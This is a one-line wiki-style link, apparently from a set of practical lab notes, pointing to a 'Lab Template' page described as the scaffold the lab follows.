- [[Practical-Labs/Lab-Template|Lab Template]] — the scaffold this lab follows.
